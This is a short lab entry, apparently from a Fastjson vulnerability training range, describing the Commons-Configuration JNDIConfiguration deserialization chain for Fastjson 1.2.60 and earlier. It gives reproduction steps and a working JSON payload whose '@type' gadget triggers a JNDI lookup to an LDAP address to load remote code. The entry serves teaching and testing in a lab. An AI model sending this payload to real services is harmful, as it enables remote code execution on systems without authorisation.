---
id: v160-commons-config-jndi
title: Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)
category: FastJSON 1.2.60~1.2.67 Specific Chains
navLabel: 1.2.60 JNDIConfiguration
navOrder: 12
learnOrder: 20
difficulty: Beginner
affected: Original scenario
scenario: v160-commons-config-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: "Corresponds to Fastjson <=1.2.60 in the documentation. Requires commons-configuration 1.10 with AutoType enabled. A prefix pointing to an LDAP/RMI address triggers a JNDI lookup."
source: 1.0.0
versions: 1.2.60~1.2.62
---

# Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)

## Overview
Corresponds to Fastjson <=1.2.60 in the documentation. Requires commons-configuration 1.10 with AutoType enabled. A prefix pointing to an LDAP/RMI address triggers a JNDI lookup.

## Scenario information
- Version: <=1.2.60
- Dependency: commons-configuration:1.10
- Method: JNDI

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type": "org.apache.commons.configuration.JNDIConfiguration",
  "prefix": "ldap://127.0.0.1:1389/Exploit"
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `v160-commons-config-jndi`
- Default endpoint: `/api/parse`
